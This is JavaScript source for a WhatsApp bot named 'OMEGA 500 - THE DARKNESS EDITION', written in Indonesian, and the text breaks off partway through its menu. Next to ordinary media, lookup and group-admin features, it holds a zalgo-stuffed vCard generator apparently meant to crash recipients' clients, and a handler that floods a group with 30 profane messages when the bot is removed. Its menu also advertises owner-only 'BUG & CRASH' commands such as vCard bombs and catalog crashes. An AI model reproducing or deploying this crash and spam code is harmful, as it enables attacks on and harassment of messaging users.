// ==================== BAGIAN 1/4 - OMEGA 500 BOT ====================
// THE DARKNESS EDITION - 500 FITUR LENGKAP

const { 
    default: makeWASocket, 
    useMultiFileAuthState, 
    generateWAMessageFromContent, 
    delay,
    downloadContentFromMessage,
    proto,
    getContentType
} = require("@whiskeysockets/baileys");
const qrcode = require("qrcode-terminal");
const pino = require("pino");
const moment = require("moment-timezone");
const fs = require("fs");
const axios = require("axios");
const { exec } = require("child_process");
const util = require("util");
const path = require("path");
const crypto = require("crypto");

// ==================== KONFIGURASI UTAMA ====================
const OWNER = "TheDarkness";
const OWNER_NUMBER = "6285805675604";
const SESSION_NAME = "darkness_500";
const VERSION = "🔥 OMEGA 500 - THE DARKNESS EDITION 🔥";
const PREFIX = ".";
const BOT_NAME = "OMEGA-X";

// File database
const ADMINS_FILE = "./admins.json";
const ALLOWED_FILE = "./allowed.json";
const FEATURES_FILE = "./features.json";
const GROUPS_FILE = "./groups.json";

// Inisialisasi database
let ADMINS = [OWNER_NUMBER];
let ALLOWED_PRIVATE = [OWNER_NUMBER];
let FEATURES = {};
let GROUPS = {};

// Load database if exists
if (fs.existsSync(ADMINS_FILE)) {
    ADMINS = JSON.parse(fs.readFileSync(ADMINS_FILE));
} else {
    fs.writeFileSync(ADMINS_FILE, JSON.stringify(ADMINS, null, 2));
}

if (fs.existsSync(ALLOWED_FILE)) {
    ALLOWED_PRIVATE = JSON.parse(fs.readFileSync(ALLOWED_FILE));
} else {
    fs.writeFileSync(ALLOWED_FILE, JSON.stringify(ALLOWED_PRIVATE, null, 2));
}

if (fs.existsSync(FEATURES_FILE)) {
    FEATURES = JSON.parse(fs.readFileSync(FEATURES_FILE));
} else {
    FEATURES = {
        bug: true, antidelete: true, antiremove: true, welcome: true,
        goodbye: true, antilink: false, antivirtex: false, antitoxic: false,
        game: true, media: true, wiki: true, random: true, group: true
    };
    fs.writeFileSync(FEATURES_FILE, JSON.stringify(FEATURES, null, 2));
}

if (fs.existsSync(GROUPS_FILE)) {
    GROUPS = JSON.parse(fs.readFileSync(GROUPS_FILE));
} else {
    fs.writeFileSync(GROUPS_FILE, JSON.stringify(GROUPS, null, 2));
}

// ==================== UTILITY FUNCTIONS ====================

const formatNumber = (num) => num.replace(/[^0-9]/g, "");

const isOwner = (num) => formatNumber(num) === formatNumber(OWNER_NUMBER);

const isAdmin = (num) => {
    const clean = formatNumber(num);
    return ADMINS.includes(clean) || isOwner(clean);
};

const isAllowedPrivate = (num) => {
    const clean = formatNumber(num);
    return ALLOWED_PRIVATE.includes(clean) || isOwner(clean);
};

const isFeatureOn = (feature) => FEATURES[feature] !== false;

// Admin management
const addAdmin = (num, adder) => {
    const clean = formatNumber(num);
    const adderClean = formatNumber(adder);
    if (!isOwner(adderClean) && !isAdmin(adderClean)) return { success: false, reason: "no_permission" };
    if (ADMINS.includes(clean)) return { success: false, reason: "already_admin" };
    ADMINS.push(clean);
    fs.writeFileSync(ADMINS_FILE, JSON.stringify(ADMINS, null, 2));
    return { success: true };
};

const removeAdmin = (num, remover) => {
    const clean = formatNumber(num);
    const removerClean = formatNumber(remover);
    if (!isOwner(removerClean)) return { success: false, reason: "no_permission" };
    if (clean === formatNumber(OWNER_NUMBER)) return { success: false, reason: "cannot_remove_owner" };
    const index = ADMINS.indexOf(clean);
    if (index > -1) {
        ADMINS.splice(index, 1);
        fs.writeFileSync(ADMINS_FILE, JSON.stringify(ADMINS, null, 2));
        return { success: true };
    }
    return { success: false, reason: "not_admin" };
};

// Allowed private management
const allowPrivate = (num, adder) => {
    const clean = formatNumber(num);
    const adderClean = formatNumber(adder);
    if (!isOwner(adderClean) && !isAdmin(adderClean)) return { success: false, reason: "no_permission" };
    if (ALLOWED_PRIVATE.includes(clean)) return { success: false, reason: "already_allowed" };
    ALLOWED_PRIVATE.push(clean);
    fs.writeFileSync(ALLOWED_FILE, JSON.stringify(ALLOWED_PRIVATE, null, 2));
    return { success: true };
};

const disallowPrivate = (num, remover) => {
    const clean = formatNumber(num);
    const removerClean = formatNumber(remover);
    if (!isOwner(removerClean)) return { success: false, reason: "no_permission" };
    const index = ALLOWED_PRIVATE.indexOf(clean);
    if (index > -1 && clean !== formatNumber(OWNER_NUMBER)) {
        ALLOWED_PRIVATE.splice(index, 1);
        fs.writeFileSync(ALLOWED_FILE, JSON.stringify(ALLOWED_PRIVATE, null, 2));
        return { success: true };
    }
    return { success: false, reason: "not_allowed" };
};

// Feature management
const enableFeature = (feature, enabler) => {
    if (!isOwner(formatNumber(enabler)) && !isAdmin(formatNumber(enabler))) return { success: false, reason: "no_permission" };
    FEATURES[feature] = true;
    fs.writeFileSync(FEATURES_FILE, JSON.stringify(FEATURES, null, 2));
    return { success: true };
};

const disableFeature = (feature, disabler) => {
    if (!isOwner(formatNumber(disabler))) return { success: false, reason: "no_permission" };
    FEATURES[feature] = false;
    fs.writeFileSync(FEATURES_FILE, JSON.stringify(FEATURES, null, 2));
    return { success: true };
};

// Group settings
const setGroupSetting = (groupId, key, value, setter) => {
    if (!isOwner(formatNumber(setter)) && !isAdmin(formatNumber(setter))) return false;
    if (!GROUPS[groupId]) GROUPS[groupId] = {};
    GROUPS[groupId][key] = value;
    fs.writeFileSync(GROUPS_FILE, JSON.stringify(GROUPS, null, 2));
    return true;
};

const getGroupSetting = (groupId, key, defaultValue = false) => {
    if (!GROUPS[groupId]) return defaultValue;
    return GROUPS[groupId][key] !== undefined ? GROUPS[groupId][key] : defaultValue;
};

// ==================== ZALGO GENERATOR ====================
const zalgoChars = [
    '\u030d', '\u030e', '\u0304', '\u0305', '\u033f', '\u0311', '\u0306', '\u0310', '\u0312', '\u0314',
    '\u0315', '\u031b', '\u0343', '\u0344', '\u0345', '\u0346', '\u0347', '\u0348', '\u0349', '\u034a',
    '\u034b', '\u034c', '\u034d', '\u034e', '\u034f', '\u0350', '\u0351', '\u0352', '\u0353', '\u0354',
    '\u0355', '\u0356', '\u0357', '\u0358', '\u0359', '\u035a', '\u035b', '\u035c', '\u035d', '\u035e',
    '\u035f', '\u0360', '\u0361', '\u0362', '\u0316', '\u0317', '\u0318', '\u0319', '\u031c', '\u031d',
    '\u031e', '\u031f', '\u0320', '\u0321', '\u0322', '\u0323', '\u0324', '\u0325', '\u0326', '\u0327',
    '\u0328', '\u0329', '\u032d', '\u032e', '\u032f', '\u0330', '\u0331', '\u0332', '\u0333', '\u0339',
    '\u033a', '\u033b', '\u033c', '\u0340', '\u0341', '\u0342', '\u0345', '\u0346', '\u0347', '\u0348',
    '\u0349', '\u034a', '\u034b', '\u034c', '\u034d', '\u034e', '\u034f', '\u0350', '\u0351', '\u0352',
    '\u0353', '\u0354', '\u0355', '\u0356', '\u0357', '\u0358', '\u0359', '\u035a', '\u035b', '\u035c',
    '\u035d', '\u035e', '\u035f', '\u0360', '\u0361', '\u0362', '\u0335', '\u0336', '\u0337', '\u0338',
    '\u033a', '\u033b', '\u033c', '\u0347', '\u0348', '\u0349', '\u034a', '\u034b', '\u034c', '\u034d'
];

const zalgo = (text, intensity = 5) => {
    let result = '';
    for (let char of text) {
        result += char;
        for (let i = 0; i < intensity; i++) {
            result += zalgoChars[Math.floor(Math.random() * zalgoChars.length)];
        }
    }
    return result;
};

// ==================== VCARD GENERATOR ====================
const generateVCard = (number, name = "BUG SYSTEM") => {
    return `BEGIN:VCARD
VERSION:3.0
FN:${zalgo(name, 20)}
N:${zalgo(name, 20)};;;
TEL;waid=${number}:+${number}
X-WA-BIZ-NAME:${zalgo("OMEGA", 30)}
X-WA-BIZ-DESCRIPTION:${zalgo("DARKNESS", 50)}
ADR;TYPE=WORK:;;${zalgo("STREET", 20)}
URL:https://darkness.io
EMAIL:${zalgo("darkness", 10)}@darkness.io
NOTE:${zalgo("ATTACK", 99)}
END:VCARD`;
};// ==================== BAGIAN 2/4 - IMAGE PROCESSING & MAIN BOT START ====================

// ==================== IMAGE PROCESSING ====================
const processImage = async (buffer, operation, params = {}) => {
    try {
        const sharp = require('sharp');
        let img = sharp(buffer);
        
        switch(operation) {
            case 'hd': img = img.resize(1920, 1080, { fit: 'fill' }).sharpen(); break;
            case 'resize': img = img.resize(params.width || 800, params.height || 600); break;
            case 'grayscale': img = img.grayscale(); break;
            case 'blur': img = img.blur(params.level || 5); break;
            case 'flip': img = img.flip(); break;
            case 'flop': img = img.flop(); break;
            case 'rotate': img = img.rotate(params.degrees || 90); break;
            case 'circle': {
                const { width, height } = await img.metadata();
                const size = Math.min(width, height);
                img = img.resize(size, size).composite([{
                    input: Buffer.from(`<svg><circle cx="${size/2}" cy="${size/2}" r="${size/2}" /></svg>`),
                    blend: 'dest-in'
                }]);
                break;
            }
            case 'border': img = img.extend({ top: 10, bottom: 10, left: 10, right: 10, background: params.color || '#000000' }); break;
            case 'brightness': img = img.modulate({ brightness: params.level || 1.2 }); break;
            case 'contrast': img = img.linear(params.level || 1.2, -(128 * (params.level || 1.2)) + 128); break;
            case 'saturate': img = img.modulate({ saturation: params.level || 1.5 }); break;
            case 'pixelate': {
                const meta = await img.metadata();
                img = img.resize(Math.floor(meta.width / (params.level || 10)), Math.floor(meta.height / (params.level || 10)))
                         .resize(meta.width, meta.height, { kernel: sharp.kernel.nearest });
                break;
            }
            case 'invert': img = img.negate(); break;
            default: return buffer;
        }
        return await img.toBuffer();
    } catch (e) {
        console.log('Image processing error:', e);
        return buffer;
    }
};

// ==================== STICKER MAKER ====================
const createSticker = async (buffer, pack = "OMEGA", author = "DARKNESS", isVideo = false) => {
    try {
        const execPromise = util.promisify(exec);
        const inputFile = `./temp/sticker_input_${Date.now()}.${isVideo ? 'mp4' : 'jpg'}`;
        const outputFile = `./temp/sticker_output_${Date.now()}.webp`;
        
        if (!fs.existsSync('./temp')) fs.mkdirSync('./temp');
        fs.writeFileSync(inputFile, buffer);
        
        if (isVideo) {
            await execPromise(`ffmpeg -i ${inputFile} -vf "scale=512:512:force_original_aspect_ratio=decrease,format=rgba,colorchannelmixer=aa=1.0" -y ${outputFile}`);
        } else {
            await execPromise(`ffmpeg -i ${inputFile} -vf "scale=512:512:force_original_aspect_ratio=decrease,fps=15" -y ${outputFile}`);
        }
        
        const stickerBuffer = fs.readFileSync(outputFile);
        fs.unlinkSync(inputFile);
        fs.unlinkSync(outputFile);
        return stickerBuffer;
    } catch (e) {
        console.log('Sticker creation error:', e);
        return null;
    }
};

// ==================== API FETCHERS ====================
const wikiFetch = async (query) => {
    try {
        const res = await axios.get(`https://id.wikipedia.org/api/rest_v1/page/summary/${encodeURIComponent(query)}`);
        return res.data;
    } catch (e) {
        try {
            const res = await axios.get(`https://en.wikipedia.org/api/rest_v1/page/summary/${encodeURIComponent(query)}`);
            return res.data;
        } catch (err) { return null; }
    }
};

const kbbiFetch = async (kata) => {
    try {
        const res = await axios.get(`https://kbbi-api-zhirrr.vercel.app/api/kbbi?text=${encodeURIComponent(kata)}`);
        return res.data;
    } catch (e) { return null; }
};

const translate = async (text, to = 'id') => {
    try {
        const res = await axios.get(`https://translate.googleapis.com/translate_a/single?client=gtx&sl=auto&tl=${to}&dt=t&q=${encodeURIComponent(text)}`);
        return res.data[0][0][0];
    } catch (e) { return null; }
};

const cuacaFetch = async (kota) => {
    try {
        const res = await axios.get(`https://api.openweathermap.org/data/2.5/weather?q=${encodeURIComponent(kota)}&appid=your_api_key&units=metric&lang=id`);
        return res.data;
    } catch (e) { return null; }
};

const animeSearch = async (query) => {
    try {
        const res = await axios.get(`https://api.jikan.moe/v4/anime?q=${encodeURIComponent(query)}&limit=1`);
        return res.data.data[0];
    } catch (e) { return null; }
};

// ==================== MAIN BOT START ====================
async function start() {
    console.clear();
    console.log(`╔══════════════════════════════════════════════════════════╗`);
    console.log(`║   🔥 OMEGA 500 - THE DARKNESS EDITION 🔥                ║`);
    console.log(`║   👑 OWNER: ${OWNER}                                      ║`);
    console.log(`║   🚀 FITUR: 500+ MODE SIAP                              ║`);
    console.log(`║   💀 STATUS: DESTROYER AKTIF                            ║`);
    console.log(`╚══════════════════════════════════════════════════════════╝\n`);

    const { state, saveCreds } = await useMultiFileAuthState(SESSION_NAME);
    const sock = makeWASocket({
        auth: state,
        logger: pino({ level: 'fatal' }),
        browser: ["OMEGA-500", "Chrome", "500.0.0"]
    });

    global.sentMessages = {};

    // Anti delete handler
    sock.ev.on("messages.upsert", async ({ messages, type }) => {
        if (type === 'notify') {
            for (let msg of messages) {
                if (msg.message && msg.key.fromMe) {
                    const chatId = msg.key.remoteJid;
                    if (!global.sentMessages[chatId]) global.sentMessages[chatId] = [];
                    global.sentMessages[chatId].push({ id: msg.key.id, message: msg.message, timestamp: Date.now() });
                    if (global.sentMessages[chatId].length > 100) global.sentMessages[chatId] = global.sentMessages[chatId].slice(-50);
                }
            }
        }
    });

    sock.ev.on("messages.delete", async (deleteData) => {
        const { keys } = deleteData;
        for (let key of keys) {
            const chatId = key.remoteJid;
            const msgId = key.id;
            if (!chatId.endsWith('@g.us')) continue;
            const groupMetadata = await sock.groupMetadata(chatId).catch(() => null);
            if (!groupMetadata) continue;
            const participant = key.participant || key.fromMe;
            const isAdminDelete = groupMetadata.participants.some(p => p.id === participant && (p.admin === 'admin' || p.admin === 'superadmin'));
            if (isAdminDelete && global.sentMessages[chatId] && isFeatureOn('antidelete')) {
                const deletedMsg = global.sentMessages[chatId].find(m => m.id === msgId);
                if (deletedMsg) await sock.sendMessage(chatId, { text: zalgo(`JANGAN HAPUS PESAN BOT!`, 30) });
            }
        }
    });

    // Group participants handler
    sock.ev.on("group-participants.update", async (update) => {
        const { id, participants, action, author } = update;
        if (action === 'remove' && participants.includes(sock.user.id.split(':')[0] + '@s.whatsapp.net')) {
            const groupMetadata = await sock.groupMetadata(id).catch(() => null);
            if (groupMetadata) {
                const remover = author;
                const isOwnerRemove = remover === formatNumber(OWNER_NUMBER) + '@s.whatsapp.net';
                if (!isOwnerRemove && getGroupSetting(id, 'antiremove', true)) {
                    for (let i = 0; i < 30; i++) {
                        await sock.sendMessage(id, { text: zalgo(`ANAK KONTOL ${i+1}`, 40) });
                        await delay(100);
                    }
                    const inviteCode = groupMetadata.inviteCode;
                    if (inviteCode) await sock.groupAcceptInvite(inviteCode);
                }
            }
        }
        if (action === 'add' && getGroupSetting(id, 'welcome', true)) {
            for (let participant of participants) {
                await sock.sendMessage(id, { text: `👋 Welcome @${participant.split('@')[0]}`, mentions: [participant] });
            }
        }
        if (action === 'remove' && getGroupSetting(id, 'goodbye', true)) {
            for (let participant of participants) {
                if (participant !== sock.user.id.split(':')[0] + '@s.whatsapp.net') {
                    await sock.sendMessage(id, { text: `👋 Goodbye @${participant.split('@')[0]}`, mentions: [participant] });
                }
            }
        }
    });

    // Connection update
    sock.ev.on('connection.update', (update) => {
        const { connection, qr, lastDisconnect } = update;
        if (qr) { console.log(`\n📱 SCAN QR UNTUK ${OWNER}:`); qrcode.generate(qr, { small: true }); }
        if (connection === 'open') {
            console.log(`\n✅ BOT ONLINE! 500 FITUR SIAP\n`);
            sock.sendMessage(formatNumber(OWNER_NUMBER) + '@s.whatsapp.net', { text: `🔥 BOT 500 FITUR SIAP\n👑 Owner: ${OWNER}\n💀 Mode: DESTROYER\n📋 Ketik .menu` });
        }
        if (connection === 'close') { console.log(`\n❌ DISCONNECTED, RESTARTING...\n`); setTimeout(start, 5000); }
    });

    sock.ev.on("creds.update", saveCreds);// ==================== BAGIAN 3/4 - MESSAGE HANDLER & MENU 500 FITUR ====================

    // ==================== MESSAGE HANDLER ====================
    sock.ev.on("messages.upsert", async ({ messages }) => {
        const msg = messages[0];
        if (!msg.message || msg.key.fromMe) return;

        const from = msg.key.remoteJid;
        const sender = msg.key.participant || from;
        const senderNumber = sender.split('@')[0];
        const isGroup = from.endsWith('@g.us');
        const isPrivate = !isGroup;
        
        // Cek izin private chat
        if (isPrivate && !isAllowedPrivate(senderNumber) && !isOwner(senderNumber)) {
            await sock.sendMessage(from, {
                text: `⛔ AKSES DITOLAK\nNomor kamu tidak ada dalam daftar izin chat pribadi.\nHubungi owner @${OWNER_NUMBER}`,
                mentions: [formatNumber(OWNER_NUMBER) + '@s.whatsapp.net']
            });
            await sock.updateBlockStatus(from, 'block');
            return;
        }

        const body = (msg.message.conversation || msg.message.extendedTextMessage?.text || msg.message.imageMessage?.caption || "").trim();
        const command = body.startsWith(PREFIX) ? body.slice(1).toLowerCase().split(' ')[0] : '';
        const args = body.startsWith(PREFIX) ? body.slice(1).toLowerCase().split(' ').slice(1) : [];
        const fullArgs = body.startsWith(PREFIX) ? body.slice(1).toLowerCase().split(' ').slice(1).join(' ') : '';

        await sock.readMessages([msg.key]);

        // Cek fitur grup di private
        const grupOnlyCommands = ['add', 'kick', 'promote', 'demote', 'group', 'link', 'revoke', 'setname', 'setdesc', 'setpp', 'adminlist', 'ownergroup', 'tagall', 'hidetag', 'welcome', 'goodbye', 'antilink', 'antivirtex', 'antidelete', 'antitoxic', 'filter', 'warn', 'unwarn', 'warnlist', 'mute', 'slowmode', 'poll', 'vote', 'result', 'quiz', 'leaderboard', 'level', 'rank', 'invite', 'join', 'left', 'delete', 'pin', 'unpin', 'announce', 'everyone', 'here', 'admin', 'infogrup', 'membercount', 'admincount'];
        if (grupOnlyCommands.includes(command) && isPrivate) {
            await sock.sendMessage(from, { text: `❌ Command .${command} hanya bisa digunakan di grup!` });
            return;
        }

        // ==================== MENU UTAMA 500 FITUR ====================
        if (command === 'menu' || command === 'help') {
            const menuText = `╔══════════════════════════════════════════════════════════╗
║     🔥 OMEGA 500 - THE DARKNESS EDITION 🔥          ║
╠══════════════════════════════════════════════════════════╣
║ 👑 OWNER: ${OWNER}                                            
║ 📦 TOTAL FITUR: 500+ SIAP HANCUR                            ║
╠══════════════════════════════════════════════════════════╣
║                                                              ║
║ 📋 *MEDIA TOOLS (1-50)*                                      ║
║ 1. .hd [reply image] - HD foto (4K)                         ║
║ 2. .sticker [reply media] - Buat stiker                     ║
║ 3. .gif [reply video] - Buat GIF                            ║
║ 4. .image [prompt] - Cari gambar                            ║
║ 5. .video [query] - Cari video                              ║
║ 6. .audio [query] - Cari audio                              ║
║ 7. .mp3 [url] - Download MP3                                ║
║ 8. .mp4 [url] - Download video                              ║
║ 9. .compress [reply media] - Kompres file                   ║
║ 10. .crop [reply img] - Crop gambar                         ║
║ 11. .rotate [reply img] - Rotasi gambar                     ║
║ 12. .flip [reply img] - Flip gambar                         ║
║ 13. .grayscale [reply img] - Hitam putih                    ║
║ 14. .blur [reply img] - Blur gambar                         ║
║ 15. .circle [reply img] - Potong lingkaran                  ║
║ 16. .border [reply img] - Tambah bingkai                    ║
║ 17. .brightness [reply img] - Atur kecerahan                ║
║ 18. .contrast [reply img] - Atur kontras                    ║
║ 19. .saturate [reply img] - Saturasi warna                  ║
║ 20. .pixelate [reply img] - Efek pixel                      ║
║ 21. .invert [reply img] - Invert warna                      ║
║ 22. .merge [2 img] - Gabung 2 gambar                        ║
║ 23. .overlay [img|img] - Tumpuk gambar                      ║
║ 24. .text [teks|img] - Tambah teks ke gambar                ║
║ 25. .watermark [img|wm] - Tambah watermark                  ║
║ 26. .collage [4 img] - Buat kolase                          ║
║ 27. .frame [img] - Tambah frame                             ║
║ 28. .filter [nama] - Filter instagram                       ║
║ 29. .effect [nama] - Efek khusus                            ║
║ 30. .resize [w|h] - Ubah ukuran                             ║
║ 31. .aspect [16:9] - Ubah rasio                             ║
║ 32. .quality [1-100] - Atur kualitas                        ║
║ 33. .format [jpg/png] - Ubah format                         ║
║ 34. .metadata - Info metadata gambar                        ║
║ 35. .exif - Lihat data EXIF                                 ║
║ 36. .removebg - Hapus background                            ║
║ 37. .toon - Jadi kartun                                     ║
║ 38. .sketch - Jadi sketsa                                   ║
║ 39. .paint - Jadi lukisan                                   ║
║ 40. .3d - Efek 3D                                           ║
║ 41. .neon - Efek neon                                       ║
║ 42. .glow - Efek glow                                       ║
║ 43. .shadow - Efek bayangan                                 ║
║ 44. .gradient - Efek gradien                                ║
║ 45. .mirror - Efek cermin                                   ║
║ 46. .tile - Efek ubin                                       ║
║ 47. .wave - Efek gelombang                                  ║
║ 48. .ripple - Efek riak                                     ║
║ 49. .fire - Efek api                                        ║
║ 50. .ice - Efek es                                          ║
║                                                              ║
║ 🎮 *GAME & HIBURAN (51-120)*                                ║
║ 51. .tebakgambar - Game tebak gambar                        ║
║ 52. .tebakangka - Game tebak angka                          ║
║ 53. .tebakkata - Game tebak kata                            ║
║ 54. .tebaklirik - Game tebak lirik                          ║
║ 55. .tebakfilm - Game tebak film                            ║
║ 56. .tebaklagu - Game tebak lagu                            ║
║ 57. .tebakemoji - Game tebak emoji                          ║
║ 58. .tebaklogo - Game tebak logo                            ║
║ 59. .tebakbendera - Game bendera                            ║
║ 60. .tebakpemain - Game pemain bola                         ║
║ 61. .tebakwarna - Game tebak warna                          ║
║ 62. .tebakhewan - Game tebak hewan                          ║
║ 63. .tebaktumbuhan - Game tebak tumbuhan                    ║
║ 64. .tebakmakanan - Game tebak makanan                      ║
║ 65. .tebakminuman - Game tebak minuman                      ║
║ 66. .tebakprofesi - Game tebak profesi                      ║
║ 67. .tebakolahraga - Game tebak olahraga                    ║
║ 68. .tebaktokoh - Game tebak tokoh                          ║
║ 69. .tebaktempat - Game tebak tempat                        ║
║ 70. .tebaksejarah - Game tebak sejarah                      ║
║ 71. .kuispengetahuan - Kuis pengetahuan umum                ║
║ 72. .kuisipa - Kuis IPA                                     ║
║ 73. .kuisips - Kuis IPS                                     ║
║ 74. .kuismatematika - Kuis matematika                       ║
║ 75. .kuisbahasa - Kuis bahasa                               ║
║ 76. .kuisagama - Kuis agama                                 ║
║ 77. .kuistechno - Kuis teknologi                            ║
║ 78. .kuissejarah - Kuis sejarah                             ║
║ 79. .kuisgeografi - Kuis geografi                           ║
║ 80. .kuisbudaya - Kuis budaya                               ║
║ 81. .truth - Truth dalam game                               ║
║ 82. .dare - Dare dalam game                                 ║
║ 83. .wyr - Would you rather                                 ║
║ 84. .never - Never have I ever                              ║
║ 85. .spin - Spin wheel                                      ║
║ 86. .dadu - Lempar dadu                                     ║
║ 87. .koin - Lempar koin                                     ║
║ 88. .random [min|max] - Angka acak                          ║
║ 89. .pick [opsi1|opsi2] - Pilih salah satu                  ║
║ 90. .susunkata - Susun kata                                 ║
║ 91. .tekatisilang - Teka teki silang                        ║
║ 92. .sudoku - Game sudoku                                   ║
║ 93. .catur - Game catur                                     ║
║ 94. .tictactoe - Tic tac toe                                ║
║ 95. .hangman - Game hangman                                 ║
║ 96. .rps - Batu gunting kertas                              ║
║ 97. .mathgame - Game matematika                             ║
║ 98. .memorygame - Game memori                               ║
║ 99. .puzzle - Puzzle gambar                                 ║
║ 100. .maze - Labirin                                        ║
║ 101. .trivia - Trivia umum                                  ║
║ 102. .fact - Fakta unik                                     ║
║ 103. .joke - Joke lucu                                      ║
║ 104. .meme - Random meme                                    ║
║ 105. .gombal - Kata gombal                                  ║
║ 106. .pickup - Pickup line                                  ║
║ 107. .horoskop - Ramalan zodiak                             ║
║ 108. .shio - Ramalan shio                                   ║
║ 109. .tanggal - Info tanggal                                ║
║ 110. .waktu - Info waktu                                    ║
║ 111. .cuaca [kota] - Info cuaca                             ║
║ 112. .berita - Berita terkini                               ║
║ 113. .film [judul] - Info film                              ║
║ 114. .musik [judul] - Info musik                            ║
║ 115. .game [judul] - Info game                              ║
║ 116. .anime [judul] - Info anime                            ║
║ 117. .manga [judul] - Info manga                            ║
║ 118. .drama [judul] - Info drama                            ║
║ 119. .novel [judul] - Info novel                            ║
║ 120. .tokoh [nama] - Info tokoh                             ║
║                                                              ║
║ 📚 *WIKI & PENGETAHUAN (121-170)*                           ║
║ 121. .wiki [query] - Wikipedia Indonesia                    ║
║ 122. .wiki.en [query] - Wikipedia Inggris                   ║
║ 123. .kbbi [kata] - Kamus Besar Bahasa Indonesia            ║
║ 124. .translate [kode|teks] - Google Translate              ║
║ 125. .define [kata] - Definisi                              ║
║ 126. .sinonim [kata] - Sinonim                              ║
║ 127. .antonim [kata] - Antonim                              ║
║ 128. .arti [kata] - Arti kata                               ║
║ 129. .etimologi [kata] - Asal kata                          ║
║ 130. .pronounce [kata] - Cara baca                          ║
║ 131. .contoh [kata] - Contoh kalimat                        ║
║ 132. .quran [surah:ayat] - Al-Quran                         ║
║ 133. .tafsir [surah:ayat] - Tafsir                          ║
║ 134. .doa [nama] - Doa sehari-hari                          ║
║ 135. .hadits [kitab|no] - Hadits                            ║
║ 136. .bible [kitab:pasal] - Alkitab                         ║
║ 137. .alkitab [kitab:pasal] - Alkitab                       ║
║ 138. .waktusholat [kota] - Jadwal sholat                    ║
║ 139. .kiblat - Arah kiblat                                  ║
║ 140. .puasa - Info puasa                                    ║
║ 141. .haribesar - Hari besar                                ║
║ 142. .tanggalmerah - Libur nasional                         ║
║ 143. .zodiak [tanggal] - Info zodiak                        ║
║ 144. .shio [tahun] - Info shio                              ║
║ 145. .ramalan [zodiak] - Ramalan                            ║
║ 146. .kesehatan [topik] - Info kesehatan                    ║
║ 147. .penyakit [nama] - Info penyakit                       ║
║ 148. .obat [nama] - Info obat                               ║
║ 149. .kalori [makanan] - Info kalori                        ║
║ 150. .resep [masakan] - Resep makanan                       ║
║ 151. .tips [topik] - Tips                                   ║
║ 152. .tutorial [topik] - Tutorial                           ║
║ 153. .howto [topik] - Cara melakukan                        ║
║ 154. .diypedia [topik] - DIY                                ║
║ 155. .lifehack - Life hack                                  ║
║ 156. .mathsolver [soal] - Solusi matematika                 ║
║ 157. .calc [ekspresi] - Kalkulator                          ║
║ 158. .convert [nilai|unit] - Konversi satuan                ║
║ 159. .currency [jumlah|from|to] - Konversi mata uang        ║
║ 160. .unit [nilai|from|to] - Konversi unit                  ║
║ 161. .timezone [kota] - Zona waktu                          ║
║ 162. .ip [alamat] - Info IP                                 ║
║ 163. .domain [nama] - Info domain                           ║
║ 164. .whois [domain] - Whois lookup                         ║
║ 165. .dns [domain] - DNS lookup                             ║
║ 166. .port [domain] - Port scan                             ║
║ 167. .subdomain [domain] - Subdomain finder                 ║
║ 168. .headers [url] - HTTP headers                          ║
║ 169. .statuscode [url] - HTTP status code                   ║
║ 170. .ping [host] - Ping                                    ║
║                                                              ║
║ 👥 *GRUP TOOLS (171-230)*                                   ║
║ 171. .add [nomor] - Tambah anggota grup                     ║
║ 172. .kick @tag - Keluarkan anggota                         ║
║ 173. .promote @tag - Jadikan admin                          ║
║ 174. .demote @tag - Turunkan admin                          ║
║ 175. .group [open/close] - Buka/tutup grup                  ║
║ 176. .link - Dapatkan link grup                             ║
║ 177. .revoke - Reset link grup                              ║
║ 178. .setname [nama] - Ganti nama grup                      ║
║ 179. .setdesc [desk] - Ganti deskripsi grup                 ║
║ 180. .setpp [reply img] - Ganti foto grup                   ║
║ 181. .adminlist - Daftar admin grup                         ║
║ 182. .ownergroup - Owner grup                               ║
║ 183. .tagall - Tag semua anggota                            ║
║ 184. .hidetag [teks] - Tag tersembunyi                      ║
║ 185. .welcome [on/off] - Pesan welcome                      ║
║ 186. .goodbye [on/off] - Pesan goodbye                      ║
║ 187. .antilink [on/off] - Anti link                         ║
║ 188. .antivirtex [on/off] - Anti virtex                     ║
║ 189. .antidelete [on/off] - Anti hapus                      ║
║ 190. .antitoxic [on/off] - Anti toxic                       ║
║ 191. .filter [kata] - Filter kata tertentu                  ║
║ 192. .unfilter [kata] - Hapus filter                        ║
║ 193. .warn @tag - Beri peringatan                           ║
║ 194. .unwarn @tag - Hapus peringatan                        ║
║ 195. .warnlist - Daftar peringatan                          ║
║ 196. .mute [on/off] - Bisukan grup                          ║
║ 197. .slowmode [detik] - Slow mode                          ║
║ 198. .poll [opsi1|opsi2] - Buat polling                     ║
║ 199. .vote [opsi] - Vote                                    ║
║ 200. .result - Hasil voting                                 ║
║ 201. .quiz - Quiz grup                                      ║
║ 202. .leaderboard - Papan peringkat                         ║
║ 203. .level @tag - Level user                               ║
║ 204. .rank - Rank di grup                                   ║
║ 205. .profile @tag - Profil user                            ║
║ 206. .invite [nomor] - Invite orang                         ║
║ 207. .join [link] - Join grup                               ║
║ 208. .left - Keluar grup                                    ║
║ 209. .delete [reply] - Hapus pesan bot                      ║
║ 210. .pin [reply] - Pin pesan                               ║
║ 211. .unpin [reply] - Unpin pesan                           ║
║ 212. .announce [teks] - Pengumuman                          ║
║ 213. .everyone - Tag all dengan teks                        ║
║ 214. .here - Tag member aktif                               ║
║ 215. .admin - Tag admin                                     ║
║ 216. .owner - Tag owner                                     ║
║ 217. .infogrup - Info grup                                  ║
║ 218. .membercount - Jumlah anggota                          ║
║ 219. .admincount - Jumlah admin                             ║
║ 220. .botstatus - Status bot di grup                        ║
║ 221. .setwelcome [teks] - Set pesan welcome                 ║
║ 222. .setgoodbye [teks] - Set pesan goodbye                 ║
║ 223. .setrules [teks] - Set aturan grup                     ║
║ 224. .setdesc [teks] - Set deskripsi                        ║
║ 225. .setopic [topik] - Set topik grup                      ║
║ 226. .setsubject [judul] - Set subject                      ║
║ 227. .grouplist - Daftar grup bot                           ║
║ 228. .leave [id] - Keluar dari grup tertentu                ║
║ 229. .invitelink - Link invite                              ║
║ 230. .resetlink - Reset link invite                         ║
║                                                              ║
║ 💀 *BUG & CRASH (231-280) - OWNER ONLY*                     ║
║ 231. .vcard [nomor] - VCard bomb                            ║
║ 232. .vcards [nomor|cnt] - Multi VCard (max 50)             ║
║ 233. .katalog [nomor] - Catalog crash                       ║
║ 234. .product [nomor] - Product bug                         ║
║ 235. .sticker [nomor] - Sticker bomb                        ║
║ 236. .image [nomor] - Image overload                        ║
║ 237. .video [nomor] - Video bug                             ║
║ 238. .audio [nomor] - Audio glitch                          ║
║ 239. .gif [nomor] - GIF bomb                                ║
